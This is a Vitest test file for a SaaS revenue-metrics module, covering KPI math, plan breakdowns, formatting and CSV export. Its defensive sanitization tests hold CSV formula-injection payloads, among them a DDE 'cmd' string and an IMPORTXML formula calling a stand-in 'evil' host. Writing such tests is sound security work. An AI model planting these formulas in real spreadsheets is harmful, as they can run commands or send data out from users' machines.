import { describe, expect, it } from "vitest";
import {
  calculateKpis,
  calculatePlanBreakdown,
  customersToCsv,
  formatCurrency,
  formatPercent,
  sanitizeCsvCell,
} from "@/lib/metrics";
import type { Customer, MonthlyRevenuePoint } from "@/lib/types";

const sampleCustomers: Customer[] = [
  {
    id: "c1",
    workspaceId: "ws_test",
    company: "Alfa S.A.",
    contactName: "Ana",
    email: "ana@alfa.mx",
    plan: "enterprise",
    status: "active",
    mrr: 30000,
    seats: 20,
    createdAt: "2026-01-01",
    lastActiveAt: "2026-12-20",
  },
  {
    id: "c2",
    workspaceId: "ws_test",
    company: "Beta Logistics",
    contactName: "Luis",
    email: "luis@beta.mx",
    plan: "pro",
    status: "active",
    mrr: 10000,
    seats: 8,
    createdAt: "2026-02-01",
    lastActiveAt: "2026-12-20",
  },
  {
    id: "c3",
    workspaceId: "ws_test",
    company: "Gamma Trial",
    contactName: "Eva",
    email: "eva@gamma.mx",
    plan: "starter",
    status: "trialing",
    mrr: 5000,
    seats: 3,
    createdAt: "2026-12-10",
    lastActiveAt: "2026-12-20",
  },
  {
    id: "c4",
    workspaceId: "ws_test",
    company: "Delta Cancelada",
    contactName: "Omar",
    email: "omar@delta.mx",
    plan: "starter",
    status: "canceled",
    mrr: 5000,
    seats: 4,
    createdAt: "2025-11-01",
    lastActiveAt: "2026-10-10",
  },
];

const sampleSeries: MonthlyRevenuePoint[] = [
  {
    month: "2026-11",
    label: "Nov",
    mrr: 35000,
    newMrr: 5000,
    expansionMrr: 1000,
    contractionMrr: 0,
    churnedMrr: 0,
    activeCustomers: 2,
  },
  {
    month: "2026-12",
    label: "Dic",
    mrr: 40000,
    newMrr: 4000,
    expansionMrr: 3500,
    contractionMrr: 500,
    churnedMrr: 2000,
    activeCustomers: 2,
  },
];

describe("metrics", () => {
  it("calcula MRR, variación, churn, NRR (sin newMrr) y ARPA correctamente", () => {
    const kpis = calculateKpis(sampleCustomers, sampleSeries);
    expect(kpis.mrr).toBe(40000);
    expect(kpis.previousMrr).toBe(35000);
    expect(kpis.mrrDeltaPct).toBeCloseTo(14.29, 2);
    expect(kpis.activeCustomers).toBe(2);
    expect(kpis.trialingCustomers).toBe(1);
    expect(kpis.churnRatePct).toBeCloseTo(5.71, 2);
    // NRR = (35000 + 3500 - 500 - 2000) / 35000 * 100 = 102.86%
    expect(kpis.netRetentionPct).toBeCloseTo(102.86, 2);
    expect(kpis.arpa).toBe(20000);
  });

  it("maneja listas vacías sin divisiones entre cero", () => {
    const kpis = calculateKpis([], []);
    expect(kpis.mrr).toBe(0);
    expect(kpis.mrrDeltaPct).toBe(0);
    expect(kpis.churnRatePct).toBe(0);
    expect(kpis.netRetentionPct).toBe(100);
    expect(kpis.arpa).toBe(0);
  });

  it("calcula el desglose por plan excluyendo cuentas canceladas", () => {
    const breakdown = calculatePlanBreakdown(sampleCustomers);
    expect(breakdown.enterprise).toEqual({ count: 1, mrr: 30000 });
    expect(breakdown.pro).toEqual({ count: 1, mrr: 10000 });
    expect(breakdown.starter).toEqual({ count: 1, mrr: 0 });
  });

  it("formatea moneda y porcentajes", () => {
    expect(formatCurrency(18500, "MXN")).toContain("18,500");
    expect(formatCurrency(690, "USD")).toContain("690");
    expect(formatPercent(4.25, true)).toBe("+4.3%");
    expect(formatPercent(-1.5, true)).toBe("-1.5%");
  });

  it("neutraliza CSV formula injection, punto y coma y respeta números", () => {
    expect(sanitizeCsvCell("=SUM(A1:A2)")).toBe("'=SUM(A1:A2)");
    expect(sanitizeCsvCell("+cmd|' /C calc'!A0")).toBe("'+cmd|' /C calc'!A0");
    expect(sanitizeCsvCell("-2+3")).toBe("'-2+3");
    expect(sanitizeCsvCell("@HYPERLINK")).toBe("'@HYPERLINK");
    expect(sanitizeCsvCell("  =1+1")).toBe("'  =1+1");
    expect(sanitizeCsvCell("Ana;=1+1")).toBe('"Ana;=1+1"');
    expect(sanitizeCsvCell(-5)).toBe("-5");
    expect(sanitizeCsvCell('Empresa "Norte", S.A.')).toBe('"Empresa ""Norte"", S.A."');
  });

  it("exporta clientes a CSV con encabezados y celdas saneadas", () => {
    const csv = customersToCsv([
      {
        ...sampleCustomers[0]!,
        company: '=IMPORTXML("http://evil","//a")',
      },
    ]);
    const lines = csv.split("\r\n");
    expect(lines[0]).toBe("ID,Empresa,Contacto,Correo,Plan,Estado,MRR,Asientos,Alta");
    expect(lines[1]).toContain("'=IMPORTXML");
  });
});
